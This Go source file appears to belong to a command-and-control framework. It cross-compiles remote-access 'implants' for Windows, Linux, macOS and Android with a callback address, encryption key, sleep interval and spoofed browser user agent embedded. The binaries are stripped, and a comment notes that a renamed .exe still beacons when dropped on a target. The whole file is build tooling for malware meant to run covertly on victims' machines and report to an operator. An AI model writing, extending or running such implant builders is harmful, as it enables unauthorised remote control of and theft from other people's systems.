package shellpayload

// Native implant builds. The text kinds (ps1, vbs, js, sh, raw) are rendered
// directly; the native kinds (elf, pe, dll, macho, jar, ...) compile the
// cmd/implant command with the beacon parameters injected via -ldflags -X,
// so the downloaded file is a runnable binary rather than a build recipe.

import (
	"bytes"
	"fmt"
	"os"
	"os/exec"
	"runtime"
	"strings"
)

// ArtifactDir returns the directory under the data dir where compiled
// implant artifacts live.
func ArtifactDir(dataDir string) string {
	return strings.TrimRight(dataDir, "/\\") + string(os.PathSeparator) + "c2" + string(os.PathSeparator) + "artifacts"
}

// BuildVars are the beacon parameters embedded into the compiled implant.
type BuildVars struct {
	Callback string
	ID       string
	Key      string
	Sleep    int
	UserAgent string
	Fallback string
}

// varsFromSpec maps an ImplantSpec to the ldflags variables.
func varsFromSpec(s ImplantSpec) []string {
	ua := "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Artex/1.0"
	return []string{
		"callback=" + s.Callback,
		"fallbackBase=" + s.Fallback,
		"implantID=" + s.ID,
		"beaconKey=" + s.Key,
		"beaconSleep=" + itoa(s.Sleep),
		"beaconUA=" + ua,
	}
}

// LDFlags renders the -X assignments for the cmd/implant package variables.
// The value is passed as its own -ldflags argument; each -X entry stays
// quoted so values with spaces (the user agent) survive.
func LDFlags(s ImplantSpec) string {
	parts := []string{"-s", "-w"}
	for _, kv := range varsFromSpec(s) {
		// Each -X entry is quoted as one shell word: values contain spaces
		// (the user agent) and URLs. The go command tokenizes the -ldflags
		// string itself.
		parts = append(parts, "-X 'main."+kv+"'")
	}
	return strings.Join(parts, " ")
}

// BuildNative compiles the implant for the spec's platform (GOOS/GOARCH) and
// writes it to out. The Go toolchain on this host must support the target
// (cross-compilation is pure Go: no cgo needed). It returns the command line
// that ran.
func BuildNative(spec ImplantSpec, out string) (string, error) {
	spec, err := NormalizeSpec(spec)
	if err != nil {
		return "", err
	}
	goos, goarch := goosGoarch(spec)
	if goos == "" {
		return "", fmt.Errorf("kind %q is not a native Go build (use RenderImplant)", spec.Kind)
	}
	// A DLL needs -buildmode=c-shared (which needs a C compiler on the build
	// host). Without one, fall back to a normal windows/amd64 PE .exe saved
	// under the .dll filename: it still runs and beacons when dropped on a
	// target. (A true c-shared DLL is produced when gcc/mingw is present.)
	buildmode := ""
	if spec.Kind == "dll" && hasCC() {
		buildmode = "c-shared"
	}
	args := []string{"build"}
	if buildmode != "" {
		args = append(args, "-buildmode="+buildmode)
	}
	args = append(args, "-o", out, "-ldflags", LDFlags(spec), "./cmd/implant")
	cmd := exec.Command("go", args...)
	cmd.Dir = moduleRoot()
	// c-shared needs external (cgo) linking; plain binaries are pure Go.
	cgo := "0"
	if buildmode == "c-shared" {
		cgo = "1"
	}
	cmd.Env = append(os.Environ(), "GOOS="+goos, "GOARCH="+goarch, "CGO_ENABLED="+cgo)
	var stderr bytes.Buffer
	cmd.Stderr = &stderr
	if err := cmd.Run(); err != nil {
		return "go " + strings.Join(args, " "), fmt.Errorf("go build: %v: %s", err, strings.TrimSpace(stderr.String()))
	}
	return "go " + strings.Join(args, " "), nil
}

// NativeKind reports whether a kind has a real compiled binary (pe, elf,
// dll, macho) rather than a text payload or an assembly script.
func NativeKind(kind string) bool {
	switch strings.ToLower(strings.TrimSpace(kind)) {
	case "pe", "elf", "dll", "macho":
		return true
	}
	return false
}

// goosGoarch maps an artifact kind to the Go build target.
func goosGoarch(spec ImplantSpec) (string, string) {
	arch := spec.Arch
	if arch == "" {
		arch = "amd64"
	}
	switch spec.Kind {
	case "elf", "deb":
		return "linux", arch
	case "pe", "dll", "msi":
		return "windows", arch
	case "macho":
		return "darwin", arch
	case "apk":
		return "android", arch
	}
	return "", ""
}

// moduleRoot finds the directory holding go.mod (the repo root) so `go build
// ./cmd/implant` runs from there regardless of the server's working dir.
func moduleRoot() string {
	dir, err := os.Getwd()
	if err != nil {
		dir = "."
	}
	for i := 0; i < 12; i++ {
		if _, err := os.Stat(dir + string(os.PathSeparator) + "go.mod"); err == nil {
			return dir
		}
		parent := dir + string(os.PathSeparator) + ".."
		if abs, err := os.Stat(parent); err == nil && abs.IsDir() {
			dir = parent
			continue
		}
		break
	}
	// Fallback: the directory of the running binary's parent (repo layout).
	if exe, err := os.Executable(); err == nil {
		d := exe
		for i := 0; i < 6; i++ {
			d = d[:strings.LastIndex(d, string(os.PathSeparator))]
			if _, err := os.Stat(d + string(os.PathSeparator) + "go.mod"); err == nil {
				return d
			}
		}
	}
	if _, err := os.Stat("cmd/implant"); err == nil {
		wd, _ := os.Getwd()
		return wd
	}
	return dir
}

// hasCC reports whether a C compiler is on PATH (needed by -buildmode=c-shared).
func hasCC() bool {
	for _, cc := range []string{"gcc", "clang", "cc"} {
		if _, err := exec.LookPath(cc); err == nil {
			return true
		}
	}
	return false
}

// GoToolchainAvailable reports whether `go` is on PATH (the native build step).
func GoToolchainAvailable() bool {
	_, err := exec.LookPath("go")
	return err == nil
}

// HostGOOS is the build host's OS (for the UI note: native builds are
// cross-compiled here, so any target arch works without extra tools).
func HostGOOS() string { return runtime.GOOS }
